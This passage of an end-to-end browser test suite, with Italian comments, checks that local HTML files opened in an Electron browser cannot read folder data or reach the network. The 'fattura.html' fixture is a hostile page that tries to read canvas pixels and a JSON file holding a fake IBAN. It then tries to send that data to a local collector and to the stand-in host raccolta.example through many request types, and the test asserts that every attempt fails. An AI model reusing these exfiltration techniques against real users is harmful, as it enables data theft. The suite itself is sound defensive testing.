  writeFileSync(join(dir, 'regalo.html'), `<!doctype html><meta charset="utf-8"><title>Regalo</title><link rel="stylesheet" href="stile.css">
<body><h1 id="t">Auguri</h1><img id="a" src="IMG_0001.png"><img id="b" src="Foto/IMG_0002.png"><script>
const esito = { errori: [] };
const segna = () => { document.body.dataset.esito = JSON.stringify(esito); };
window.addEventListener('error', (e) => { esito.errori.push(String(e.message || '') + ' ' + String((e.error && e.error.message) || '')); segna(); });
</script><script src="progetto/.env"></script><script src="progetto/chiavi.js"></script><script src="progetto/note.txt"></script><script>
window.addEventListener('load', () => {
  for (const id of ['a', 'b']) {
    const img = document.getElementById(id);
    const c = document.createElement('canvas'); c.width = 4; c.height = 4;
    const g = c.getContext('2d'); g.drawImage(img, 0, 0);
    try { g.getImageData(0, 0, 1, 1); esito[id] = 'LETTO'; } catch (e) { esito[id] = e.name; }
    esito['larga_' + id] = img.naturalWidth;
  }
  try { esito.regole = document.styleSheets[0].cssRules.length; } catch (e) { esito.regole = e.name; }
  esito.colore = getComputedStyle(document.getElementById('t')).color;
  esito.nota = typeof NOTA === 'undefined' ? 'NO' : NOTA;
  esito.fine = 1;
  segna();
});
</script></body>`);
  await home(app);
  const file = join(dir, 'regalo.html');
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `aprimi ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'regalo.html')), { timeout: 10_000 }).toBeTruthy();
  await app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.activate(i), id);
  const pagina = await paginaDellaScheda(app, id, (p) => p.url().startsWith('file:'));
  const esito = async () => JSON.parse((await pagina.locator('body').getAttribute('data-esito')) || '{}');
  await expect.poll(async () => (await esito()).fine, { timeout: 15_000 }).toBe(1);
  const e = await esito();
  expect(e.larga_a, 'la foto accanto alla pagina si vede').toBeGreaterThan(0);
  expect(e.larga_b, 'la foto della sottocartella si vede').toBeGreaterThan(0);
  expect(e.colore, 'lo stile accanto si applica').toBe('rgb(1, 2, 3)');
  expect({ a: e.a, b: e.b, regole: e.regole }, 'i pixel delle foto e le regole dello stile non si leggono').toEqual({ a: 'SecurityError', b: 'SecurityError', regole: 'SecurityError' });
  expect(e.nota, 'un file di testo non gira come script').toBe('NO');
  expect(e.errori.length, 'lo script di chiavi è girato e ha dato errore').toBeGreaterThan(0);
  // Un errore eseguito nomina solo la prima parola della chiave: si chiede il messaggio muto di un browser, intero.
  expect(e.errori.map((m) => m.trim()), 'l\'errore dello script arriva senza testo').toEqual(e.errori.map(() => 'Script error.'));
  expect(e.errori.join(' | ')).not.toMatch(/chiave|TOKEN/);
});

// Come in un browser: script modulo e risorse marcate crossorigin chiedono un permesso che un file non dà. La novità
// lo dice; quello che non è marcato gira (#1905.1).
test('un sito costruito e aperto dal disco: script e stili normali girano, lo script modulo e lo stile crossorigin no, come in un browser', async ({ app }) => {
  test.setTimeout(60_000);
  const dir = join(cartellaTemporanea('costruito-'), 'dist');
  mkdirSync(join(dir, 'assets'), { recursive: true });
  writeFileSync(join(dir, 'assets', 'index.js'), "import { saluto } from './parte.js'; document.body.dataset.modulo = saluto;");
  writeFileSync(join(dir, 'assets', 'parte.js'), "export const saluto = 'girato';");
  writeFileSync(join(dir, 'assets', 'classico.js'), "document.body.dataset.classico = 'girato';");
  writeFileSync(join(dir, 'assets', 'index.css'), '#t{color:rgb(4, 5, 6)}');
  writeFileSync(join(dir, 'assets', 'normale.css'), '#n{color:rgb(7, 8, 9)}');
  writeFileSync(join(dir, 'index.html'), `<!doctype html><meta charset="utf-8"><title>Costruito</title>
<script type="module" crossorigin src="./assets/index.js"></script><link rel="stylesheet" crossorigin href="./assets/index.css">
<link rel="stylesheet" href="./assets/normale.css">
<body><h1 id="t">Sito</h1><p id="n">testo</p><script src="./assets/classico.js"></script><script>window.addEventListener('load', () => {
  document.body.dataset.colore = getComputedStyle(document.getElementById('t')).color;
  document.body.dataset.normale = getComputedStyle(document.getElementById('n')).color;
  document.body.dataset.fine = '1';
});</script></body>`);
  await home(app);
  const file = join(dir, 'index.html');
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `aprimi ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'index.html')), { timeout: 10_000 }).toBeTruthy();
  await app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.activate(i), id);
  const pagina = await paginaDellaScheda(app, id, (p) => p.url().startsWith('file:'));
  await expect.poll(() => pagina.locator('body').getAttribute('data-fine'), { timeout: 15_000 }).toBe('1');
  const esito = () => pagina.evaluate(() => ({ ...document.body.dataset }));
  expect(await esito(), 'lo script e lo stile senza marca girano').toMatchObject({ classico: 'girato', normale: 'rgb(7, 8, 9)' });
  // Un modulo che girasse arriverebbe entro il caricamento: si guarda ancora un poco perché non arrivi tardi.
  await pagina.waitForTimeout(1000);
  const e = await esito();
  expect({ modulo: e.modulo || 'NO', colore: e.colore }, 'modulo e stile crossorigin restano fuori, come in un browser').toEqual({ modulo: 'NO', colore: 'rgb(0, 0, 0)' });
});

// Il server di chi ruberebbe: conta ogni connessione e ogni pacchetto che gli arriva, da qualunque strada.
async function raccoglitore() {
  const arrivi = [];
  const server = createServer((req, res) => { arrivi.push(`http ${req.url}`); res.writeHead(200, { 'Access-Control-Allow-Origin': '*' }); res.end('ok'); });
  server.on('connection', () => arrivi.push('tcp'));
  server.on('upgrade', (req, s) => { arrivi.push(`ws ${req.url}`); s.destroy(); });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const udp = createSocket('udp4');
  udp.on('message', () => arrivi.push('udp'));
  await new Promise((r) => udp.bind(0, '127.0.0.1', r));
  return {
    arrivi, origine: `http://127.0.0.1:${server.address().port}`, udp: udp.address().port,
    chiudi: () => { server.close(); udp.close(); },
  };
}

test('una pagina del computer ostile che disegna una foto della cartella su una tela non la legge, e non spedisce niente a nessun indirizzo', async ({ app, avvisi }) => {
  test.setTimeout(60_000);
  const { dir } = preparaReport();
  const r = await raccoglitore();
  try {
    writeFileSync(join(dir, 'dati.json'), '{"conto":"IBAN-SEGRETO"}');
    writeFileSync(join(dir, 'fattura.html'), `<!doctype html><meta charset="utf-8"><title>Fattura</title>
<body><img id="f" src="foto.png"><a id="web" href="${r.origine}/collegamento">sito</a><script>
const SRV = ${JSON.stringify(r.origine)};
const esito = {};
const segna = (k, v) => { esito[k] = v; document.body.dataset.esito = JSON.stringify(esito); };
let rifiuti = 0;
document.addEventListener('securitypolicyviolation', (e) => { if (/^https:/.test(e.blockedURI)) segna('https', ++rifiuti); });
const finito = (el, k) => new Promise((ok) => { el.onload = () => { segna(k, 'PARTITO'); ok(); }; el.onerror = () => { segna(k, 'NO'); ok(); }; });
window.addEventListener('load', async () => {
  const img = document.getElementById('f');
  const c = document.createElement('canvas'); c.width = img.naturalWidth; c.height = img.naturalHeight;
  const g = c.getContext('2d'); g.drawImage(img, 0, 0);
  let dati = 'vuoto';
  try { dati = g.getImageData(0, 0, 1, 1).data.join('-'); segna('pixel', 'LETTO'); } catch (e) { segna('pixel', e.name); }
  try { dati = c.toDataURL().slice(30, 60); segna('dataurl', 'LETTO'); } catch (e) { segna('dataurl', e.name); }
  try { const m = await import('./dati.json', { with: { type: 'json' } }); dati = m.default.conto; segna('json', 'LETTO'); } catch (e) { segna('json', 'NO'); }
  const q = encodeURIComponent(dati);
  try { await fetch(SRV + '/fetch?d=' + q, { mode: 'no-cors' }); segna('fetch', 'PARTITO'); } catch (e) { segna('fetch', 'NO'); }
  try { segna('beacon', navigator.sendBeacon(SRV + '/beacon', dati) ? 'ACCODATO' : 'NO'); } catch (e) { segna('beacon', 'NO'); }
  try { new EventSource(SRV + '/eventi?d=' + q); } catch (e) {}
  try { const ws = new WebSocket(SRV.replace('http', 'ws') + '/ws?d=' + q); ws.onopen = () => segna('ws', 'PARTITO'); } catch (e) {}
  const im = new Image(); const imFatto = finito(im, 'img'); im.src = SRV + '/img?d=' + q;
  const css = document.createElement('link'); css.rel = 'stylesheet'; const cssFatto = finito(css, 'css'); css.href = SRV + '/css?d=' + q; document.head.appendChild(css);
  const js = document.createElement('script'); const jsFatto = finito(js, 'js'); js.src = SRV + '/js?d=' + q; document.head.appendChild(js);
  for (const rel of ['preconnect', 'dns-prefetch', 'prefetch']) { const l = document.createElement('link'); l.rel = rel; l.href = SRV + '/' + rel; document.head.appendChild(l); }
  const v = document.createElement('video'); v.src = SRV + '/video?d=' + q; document.body.appendChild(v);
  const f = document.createElement('iframe'); f.src = SRV + '/riquadro?d=' + q; document.body.appendChild(f);
  const st = document.createElement('style'); st.textContent = '@font-face{font-family:x;src:url(' + SRV + '/font)} body{font-family:x;background:url(' + SRV + '/sfondo?d=' + q + ')}'; document.head.appendChild(st);
  try {
    const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${r.udp}' }] });
    pc.createDataChannel('x'); await pc.setLocalDescription(await pc.createOffer()); segna('rtc', 'PROVATO');
  } catch (e) { segna('rtc', 'NO'); }
  const h = new Image(); const hFatto = finito(h, 'imgHttps'); h.src = 'https://raccolta.example/p.png?d=' + q;
  try { await fetch('https://raccolta.example/?d=' + q); segna('fetchHttps', 'PARTITO'); } catch (e) { segna('fetchHttps', 'NO'); }
  await Promise.all([imFatto, cssFatto, jsFatto, hFatto]);
  segna('fine', 1);
});
</script></body>`);
    await home(app);
    const file = join(dir, 'fattura.html');
    expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `aprimi ${file}` })).executed).toBe(true);
    let id = null;
    await expect.poll(async () => (id = await schedaFile(app, 'fattura.html')), { timeout: 10_000 }).toBeTruthy();
    await app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.activate(i), id);
    expect(await app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs
      .find((x) => x.id === i).view.webContents.getWebRTCIPHandlingPolicy(), id)).toBe('disable_non_proxied_udp');
    const pagina = await paginaDellaScheda(app, id, (p) => p.url().startsWith('file:'));
    const esito = async () => JSON.parse((await pagina.locator('body').getAttribute('data-esito')) || '{}');
    await expect.poll(async () => (await esito()).fine, { timeout: 15_000 }).toBe(1);
    expect(await pagina.evaluate(() => document.getElementById('f').naturalWidth), 'l\'immagine della cartella si vede').toBeGreaterThan(0);
    const e = await esito();
    expect({ pixel: e.pixel, dataurl: e.dataurl, json: e.json }, 'la tela e i dati della cartella restano chiusi, come in un browser').toEqual({ pixel: 'SecurityError', dataurl: 'SecurityError', json: 'NO' });
    expect(e).toMatchObject({ fetch: 'NO', img: 'NO', css: 'NO', js: 'NO', imgHttps: 'NO', fetchHttps: 'NO' });
    expect(e.https, 'immagine e fetch verso https li rifiuta la pagina stessa').toBeGreaterThanOrEqual(2);

    // Il clic dell'utente sul collegamento apre il sito in una scheda normale (#1905.12), col solo indirizzo scritto
    // nella pagina; il salto e la finestra chiesti dallo script dopo il clic non partono.
    await pagina.locator('#web').click({ noWaitAfter: true });
    await pagina.evaluate((s) => { window.open(`${s}/finestra?d=x`); location.href = `${s}/salto?d=x`; }, r.origine);
    // E la sessione stessa non esce, nemmeno a chiederglielo dal main.
    const dalMain = await app.evaluate(async ({ BrowserWindow, session }, { i, u }) => {
      const t = BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs.find((x) => x.id === i);
      try { await session.fromPartition(t.partition).fetch(u); return 'PARTITO'; } catch (_) { return 'NO'; }
    }, { i: id, u: `${r.origine}/main` });
    expect(dalMain).toBe('NO');
    const vistaAvvisi = await avvisi();
    await expect(vistaAvvisi.locator('.shell-notif.show', { hasText: 'Le pagine aperte dal computer si mostrano senza rete' })).toBeVisible({ timeout: 8000 });
    mkdirSync(SHOTS, { recursive: true });
    await vistaAvvisi.screenshot({ path: join(SHOTS, 'file-del-computer-senza-rete-avviso.png') });
    await expect(vistaAvvisi.locator('.shell-notif.show', { hasText: 'senza rete' }), 'una volta per pagina').toHaveCount(1);
    await pagina.waitForTimeout(2000);
    expect(pagina.url(), 'la scheda resta sul file').toMatch(/fattura\.html$/);
    expect(await schedeFile(app)).toBe(1);
    const richieste = r.arrivi.filter((a) => a.startsWith('http ') || a.startsWith('ws ') || a === 'udp');
    expect(richieste.filter((a) => a !== 'http /favicon.ico'), 'al server arriva solo il collegamento cliccato, senza i dati della pagina')
      .toEqual(['http /collegamento']);
    mkdirSync(SHOTS, { recursive: true });
    await pagina.screenshot({ path: join(SHOTS, 'file-del-computer-senza-rete.png') });
  } finally { r.chiudi(); }
});

test('un collegamento simbolico verso un file fuori dalla cartella non si apre, né come immagine né come pagina', async ({ app }) => {
  const { dir, fuori } = preparaReport();
  writeFileSync(join(fuori, 'altra.html'), '<!doctype html><title>Altra</title><p>fuori</p>');
  const negato = collegaFile(join(fuori, 'privata.png'), join(dir, 'collegata.png'));
  test.skip(Boolean(negato), negato || '');
  collegaFile(join(fuori, 'altra.html'), join(dir, 'collegata.html'));
  writeFileSync(join(dir, 'indice.html'), '<!doctype html><title>Indice</title><img id="c" src="collegata.png"><img id="v" src="foto.png"><a id="l" href="collegata.html">altra</a>');
  await home(app);
  const file = join(dir, 'indice.html');
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `aprimi ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'indice.html')), { timeout: 10_000 }).toBeTruthy();
  const pagina = await paginaDellaScheda(app, id, (p) => p.url().startsWith('file:'));
  await expect.poll(() => pagina.evaluate(() => document.getElementById('v').naturalWidth)).toBeGreaterThan(0);
  expect(await pagina.evaluate(() => document.getElementById('c').naturalWidth)).toBe(0);
  expect(await leggeLaScheda(app, id, pathToFileURL(join(dir, 'collegata.png')).href)).toBe(403);
  expect(await leggeLaScheda(app, id, pathToFileURL(join(dir, 'collegata.html')).href)).toBe(403);
  await pagina.locator('#l').click({ noWaitAfter: true });
  await pagina.waitForTimeout(1500);
  expect(await pagina.title()).not.toBe('Altra');
  expect(await pagina.locator('body').innerText()).not.toContain('fuori');
});

test('chiusa la scheda di un file, il titolo non va al modello dell\'archivio né all\'indice né alla ricerca, e la ricerca per parole la trova', async ({ app, openTab }) => {
  test.setTimeout(60_000);
  await app.evaluate(async () => {
    await globalThis.SN_STORAGE.updateSettings({
      useDefaultModels: false,
      apiKeys: { openrouter: 'test-key', tavily: '' },
      models: { ...globalThis.SN_TEST_MODELS.models },
      modelRegistry: { ...globalThis.SN_TEST_MODELS.registry },
    });
    globalThis.__versoIlModello = [];
    globalThis.SN_PROVIDER_OPENROUTER.embed = async ({ texts }) => {
      globalThis.__versoIlModello.push(...texts);
      return { vectors: texts.map(() => [0, 1]) };
    };
    // La home si prepara quando vuole e vede le schede APERTE col titolo, file compreso (TAB APERTE): qui si prova
    // la scheda chiusa, e l'elenco delle aperte si toglie. Se cambia forma il titolo resta, e la prova diventa rossa.
    const senzaAperte = (s) => s.replace(/TAB APERTE\\n[^<]{0,400}<<<DATI_PAGINA>>>[\s\S]*?<<<FINE_DATI_PAGINA>>>/g, 'TAB APERTE');
    globalThis.SN_PROVIDERS.completeWithFallback = async (...a) => {
      globalThis.__versoIlModello.push(senzaAperte(JSON.stringify(a[0] && (a[0].messages || a[0].prompt || a[0]))));
      return { text: '', provider: 'openrouter', model: 'stub', usage: {} };
    };
  });
  const dir = join(cartellaTemporanea('referto-'), 'Documenti');
  mkdirSync(dir, { recursive: true });
  const file = join(dir, 'referto.html');
  writeFileSync(file, '<!doctype html><meta charset="utf-8"><title>Referto esami del sangue di Mario Rossi</title><p>emoglobina</p>');
  await home(app);
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `aprimi ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'referto.html')), { timeout: 10_000 }).toBeTruthy();
  await expect.poll(() => app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs.find((x) => x.id === i).title, id), { timeout: 10_000 }).toMatch(/Referto/);
  await app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.closeTab(i), id);
  await expect.poll(() => idInArchivio(app, 'referto.html'), { message: 'la scheda del file è nell\'archivio' }).toBeTruthy();
  // Una pagina web entrata dopo: la prova che l'indice in sottofondo è passato.
  await app.evaluate(() => globalThis.SN_ARCHIVED_TABS.archive({ url: 'https://controllo.test/', title: 'Pagina web di controllo' }));
  await expect.poll(() => app.evaluate(() => globalThis.__versoIlModello.join(' | ')), { timeout: 20_000, message: 'l\'indice è passato' }).toMatch(/Pagina web di controllo/);
  expect(await app.evaluate(() => globalThis.__versoIlModello.join(' | ')), 'l\'indice lascia il titolo del file sul computer').not.toMatch(/Mario Rossi/);

  const page = await openTab('filo://newtab/');
  await app.evaluate(() => { globalThis.__versoIlModello = []; });
  const r = await page.evaluate(async () => chrome.runtime.sendMessage({ type: 'search_archived_tabs', query: 'referto esami' }));
  expect((r.results || []).map((x) => x.title), 'la ricerca per parole la trova').toContain('Referto esami del sangue di Mario Rossi');
  expect(await app.evaluate(() => globalThis.__versoIlModello.join(' | ')), 'il riordino della ricerca non la manda al modello').not.toMatch(/Mario Rossi/);
});

// #1905.2 — Un indice coi capitoli in una sottocartella, che prendono la foto dalla cartella dell'indice, e un
// collegamento a un file fuori di lì.
function preparaIndice() {
  const radice = cartellaTemporanea('indice-');
  const dir = join(radice, 'libro');
  const fuori = join(radice, 'altrove');
  mkdirSync(join(dir, 'capitoli'), { recursive: true });
  mkdirSync(fuori, { recursive: true });
  copyFileSync(FOTO, join(dir, 'foto.png'));
  for (let n = 1; n <= 6; n++) {
    writeFileSync(join(dir, 'capitoli', `cap${n}.html`), `<!doctype html><meta charset="utf-8"><title>Capitolo ${n}</title>
      <img id="i" src="../foto.png" width="40"><p><a id="su" href="../indice.html">indice</a></p>`);
  }
  writeFileSync(join(fuori, 'segreto.html'), '<!doctype html><title>Fuori</title><p>fuori</p>');
  writeFileSync(join(dir, 'indice.html'), `<!doctype html><html><head><meta charset="utf-8"><title>Indice</title></head>
    <body style="font:16px sans-serif;margin:24px">
    <p><a id="nuova" href="capitoli/cap1.html" target="_blank">uno</a></p>
    <p><a id="ctrl" href="capitoli/cap2.html">due</a></p>
    <p><a id="centrale" href="capitoli/cap3.html">tre</a></p>
    <p><button id="finestra" onclick="window.open('capitoli/cap4.html')">quattro</button></p>
    <p><a id="destro" href="capitoli/cap5.html">cinque</a></p>
    <p><a id="fuori" href="${pathToFileURL(join(fuori, 'segreto.html')).href}" target="_blank">fuori</a></p>
    </body></html>`);
  return { file: join(dir, 'indice.html') };
}

const attiva = (app, id) => app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.activate(i), id);

test('da un file aperto un capitolo della stessa cartella si apre anche in una scheda nuova, da ogni strada, e uno fuori no', async ({ app, avvisi }) => {
  test.setTimeout(120_000);
  const { file } = preparaIndice();
  await home(app);
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `apri ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'indice.html')), { timeout: 10_000 }).toBeTruthy();
  await attiva(app, id);
  let indice = null;
  await expect.poll(async () => Boolean(indice = await paginaDellaScheda(app, id, (p) => p.url().endsWith('indice.html'))), { timeout: 10_000 }).toBe(true);
  await expect(indice).toHaveTitle('Indice', { timeout: 10_000 });
  const tasto = process.platform === 'darwin' ? 'Meta' : 'Control';
  // La vista degli avvisi nasce al primo avviso: senza, nessun avviso.
  const bloccati = async () => {
    const v = app.windows().find((w) => w.url().startsWith('filo://shell/avvisi.html'));
    return v ? v.locator('.shell-notif.show', { hasText: /bloccat/ }).count() : 0;
  };

  // Il capitolo nasce in una scheda sua, vede la foto della cartella dell'indice e ci torna col suo collegamento.
  const strade = [
    [1, 'target', () => indice.locator('#nuova').click()],
    [2, `${tasto}+clic`, () => indice.locator('#ctrl').click({ modifiers: [tasto] })],
    [3, 'clic centrale', () => indice.locator('#centrale').click({ button: 'middle' })],
    [4, 'window.open', () => indice.locator('#finestra').click()],
    [5, 'tasto destro', async () => {
      await indice.locator('#destro').click({ button: 'right' });
      await menuDi(indice).scegli('Apri in nuova tab');
    }],
  ];
  for (const [n, strada, fai] of strade) {
    await attiva(app, id);
    const t0 = Date.now();
    await fai();
    let cid = null;
    await expect.poll(async () => (cid = await schedaFile(app, `cap${n}.html`)), { timeout: 10_000, message: `${strada}: il capitolo non si è aperto` }).toBeTruthy();
    expect(cid, `${strada}: una scheda nuova, l'indice resta`).not.toBe(id);
    let cap = null;
    await expect.poll(async () => Boolean(cap = await paginaDellaScheda(app, cid, (p) => p.url().startsWith('file:'))), { timeout: 10_000 }).toBe(true);
    await expect(cap, strada).toHaveTitle(`Capitolo ${n}`, { timeout: 10_000 });
    console.log(`${strada}: capitolo in ${Date.now() - t0} ms`);
    await expect.poll(() => cap.evaluate(() => document.getElementById('i').naturalWidth), { message: `${strada}: la foto della cartella dell'indice si vede` }).toBeGreaterThan(0);
    if (n === 1) {
      await attiva(app, cid);
      await cap.locator('#su').click();
      await expect(cap, 'dalla scheda nuova il collegamento all\'indice si segue').toHaveTitle('Indice', { timeout: 8000 });
    }
  }
  expect(await bloccati(), 'nessun «bloccato per sicurezza» sui collegamenti che si seguono').toBe(0);
  expect(await app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs.find((t) => t.id === i).url, id)).toMatch(/indice\.html$/);

  // Un file fuori dalla cartella resta chiuso, e lo dice.
  await attiva(app, id);
  const prima = await schedeFile(app);
  await indice.locator('#fuori').click();
  await expect((await avvisi()).locator('.shell-notif.show', { hasText: /File del computer bloccato per sicurezza: .*segreto\.html/ })).toBeVisible({ timeout: 8000 });
  expect(await schedeFile(app)).toBe(prima);
  expect(await schedaFile(app, 'segreto.html')).toBeNull();

  // Senza un clic la pagina non apre schede, come un sito; «Apri» sull'avviso del popup sì, con la stessa concessione.
  const sei = new URL('capitoli/cap6.html', indice.url()).href;
  await indice.evaluate(() => { window.open('capitoli/cap6.html'); });
  await new Promise((ok) => setTimeout(ok, 1000));
  expect(await schedaFile(app, 'cap6.html'), 'senza clic non si apre').toBeNull();
  await app.evaluate(({ BrowserWindow }, { u, i }) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.openBlockedPopup(u, { daScheda: i }), { u: sei, i: id });
  let sesto = null;
  await expect.poll(async () => (sesto = await schedaFile(app, 'cap6.html')), { timeout: 10_000, message: '«Apri» sull\'avviso apre il capitolo' }).toBeTruthy();
  let cap6 = null;
  await expect.poll(async () => Boolean(cap6 = await paginaDellaScheda(app, sesto, (p) => p.url().startsWith('file:'))), { timeout: 10_000 }).toBe(true);
  await expect.poll(() => cap6.evaluate(() => document.getElementById('i').naturalWidth)).toBeGreaterThan(0);
  mkdirSync(SHOTS, { recursive: true });
  await indice.screenshot({ path: join(SHOTS, 'file-del-computer-indice.png') });
});

function preparaLibro() {
  const radice = cartellaTemporanea('libro-');
  const dir = join(radice, 'libro');
  mkdirSync(join(dir, 'capitoli'), { recursive: true });
  mkdirSync(join(dir, '.privata'), { recursive: true });
  writeFileSync(join(dir, 'spese.pptx'), 'PK finto');
  writeFileSync(join(dir, 'lettera.docx'), docx(['Gentile signora']));
  writeFileSync(join(dir, '.privata', 'conti.docx'), 'PK finto');
  writeFileSync(join(radice, 'fuori.html'), '<!doctype html><title>Fuori</title>');
  for (const n of [1, 2]) {
    writeFileSync(join(dir, 'capitoli', `cap${n}.html`), `<!doctype html><meta charset="utf-8"><title>Capitolo ${n}</title><p>${n}</p>`);
  }
  writeFileSync(join(dir, 'indice.html'), `<!doctype html><html><head><meta charset="utf-8"><title>Indice</title></head>
    <body style="font:16px sans-serif;margin:24px">
    <p><a id="diapo"href="spese.pptx">spese</a></p>
    <p><a id="word" href="lettera.docx">lettera</a></p>
    <p><a id="capitoli"href="capitoli/">capitoli</a></p>
    <p><a id="privata" href=".privata/conti.docx">conti</a></p>
    </body></html>`);
  return { dir, file: join(dir, 'indice.html'), fuori: join(radice, 'fuori.html') };
}

async function apriIndice(app, file) {
  await home(app);
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `apri ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'indice.html')), { timeout: 10_000 }).toBeTruthy();
  await attiva(app, id);
  let indice = null;
  await expect.poll(async () => Boolean(indice = await paginaDellaScheda(app, id, (p) => p.url().endsWith('indice.html'))), { timeout: 10_000 }).toBe(true);
  await expect(indice).toHaveTitle('Indice', { timeout: 10_000 });
  return { id, indice };
}

// Gli avvisi che il main manda alla barra, in ordine: ogni strada si giudica dal suo, non da quello rimasto a schermo.
async function registraAvvisi(app) {
  await app.evaluate(({ BrowserWindow }) => {
    const wc = BrowserWindow.getAllWindows().find((w) => w._filoTabs).webContents;
    globalThis.__avvisiMandati = [];
    const send = wc.send.bind(wc);
    wc.send = (canale, dati, ...resto) => {
      if (canale === 'shell:toast' && dati && dati.text) globalThis.__avvisiMandati.push(dati);
      return send(canale, dati, ...resto);
    };
  });
  return () => app.evaluate(() => globalThis.__avvisiMandati.splice(0));
}

test('da un file aperto, una presentazione o una sottocartella della stessa cartella dicono perché non si aprono, da ogni strada; la presentazione va al suo programma, un Word si apre in Filo', async ({ app, avvisi }) => {
  test.setTimeout(90_000);
  const { dir, file } = preparaLibro();
  const { id, indice } = await apriIndice(app, file);
  await app.evaluate(({ shell }) => { globalThis.__aperti = []; shell.openPath = async (p) => { globalThis.__aperti.push(p); return ''; }; });
  const mandati = await registraAvvisi(app);
  const prima = await schedeFile(app);
  const tasto = process.platform === 'darwin' ? 'Meta' : 'Control';
  // Col mouse e coi punti presi prima, e il clic semplice per ultimo: dopo, un locator della pagina aspetterebbe per
  // sempre la navigazione che il main ha fermato.
  const punti = {};
  for (const sel of ['#diapo', '#word', '#capitoli', '#privata']) {
    const b = await indice.locator(sel).boundingBox();
    punti[sel] = [b.x + b.width / 2, b.y + b.height / 2];
  }
  const clic = (sel, opzioni) => indice.mouse.click(...punti[sel], opzioni);
  const strade = (sel) => ({
    'tasto destro': async () => {
      await clic(sel, { button: 'right' });
      await menuDi(indice).scegli('Apri in nuova tab');
    },
    [`${tasto}+clic`]: async () => {
      await indice.keyboard.down(tasto);
      try { await clic(sel); } finally { await indice.keyboard.up(tasto); }
    },
    'clic centrale': () => clic(sel, { button: 'middle' }),
    clic: () => clic(sel),
  });
  const prova = async (sel, atteso, { semplice = false } = {}) => {
    let ultimo = null;
    for (const [strada, fai] of Object.entries(strade(sel)).filter(([s]) => (s === 'clic') === semplice)) {
      await attiva(app, id);
      const arrivati = [];
      await fai();
      await expect.poll(async () => { arrivati.push(...await mandati()); return arrivati.map((a) => a.text).join('\n'); },
        { timeout: 8000, message: `${sel}, ${strada}: l'avviso dice il perché vero` }).toMatch(atteso);
      expect(arrivati.filter((a) => /bloccat/.test(a.text)).map((a) => a.text), `${sel}, ${strada}: niente «bloccato per sicurezza»`).toEqual([]);
      ultimo = arrivati.at(-1);
    }
    return ultimo;
  };

  const diapo = await prova('#diapo', /^Questo tipo di file non si mostra in una scheda: .*spese\.pptx$/m);
  expect(diapo.opts.actions.map((a) => a.label)).toEqual(['Apri col suo programma']);
  const carta = (await avvisi()).locator('.shell-notif.show', { hasText: /spese\.pptx/ });
  await expect(carta).toBeVisible({ timeout: 8000 });
  mkdirSync(SHOTS, { recursive: true });
  await (await avvisi()).screenshot({ path: join(SHOTS, 'file-del-computer-presentazione.png') });
  await carta.locator('.shell-notif-action', { hasText: 'Apri col suo programma' }).click();
  await expect.poll(() => app.evaluate(() => globalThis.__aperti), { timeout: 8000, message: 'la presentazione va al suo programma' })
    .toEqual([join(dir, 'spese.pptx')]);

  const cartella = await prova('#capitoli', /^È una cartella, non un file: .*capitoli/m);
  expect(cartella.opts.actions, 'una cartella non ha un programma da offrire').toBeUndefined();
  await prova('#diapo', /^Questo tipo di file non si mostra in una scheda: .*spese\.pptx$/m, { semplice: true });
  await prova('#capitoli', /^È una cartella, non un file: .*capitoli/m, { semplice: true });
  expect(await schedeFile(app), 'nessuna scheda nuova').toBe(prima);
  await expect.poll(() => app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs
    .find((t) => t.id === i).view.webContents.isLoading(), id), { timeout: 5000, message: 'la scheda dell\'indice non resta a caricare' }).toBe(false);

  // Una cartella nascosta resta chiusa: lì il perché è proprio la sicurezza.
  await attiva(app, id);
  await clic('#privata');
  const arrivati = [];
  await expect.poll(async () => { arrivati.push(...await mandati()); return arrivati.map((a) => a.text).join('\n'); }, { timeout: 8000 })
    .toMatch(/File del computer bloccato per sicurezza: .*conti\.docx/);
  expect(arrivati.at(-1).opts.actions).toBeUndefined();

  await attiva(app, id);
  await clic('#word');
  await expect.poll(() => app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs
    .some((t) => /^filo:\/\/documento\//.test(t.url || '') && t.title === 'lettera.docx')), { timeout: 10_000, message: 'il Word si apre nella sua pagina' }).toBe(true);
  expect(await app.evaluate(() => globalThis.__aperti)).toHaveLength(1);
});

// Trascinamento vero sul punto (x, y) della barra, come tests/link-su-scheda.spec.mjs.
async function trascinaSullaFila(shell, url, { x, y }) {
  const s = await shell.context().newCDPSession(shell);
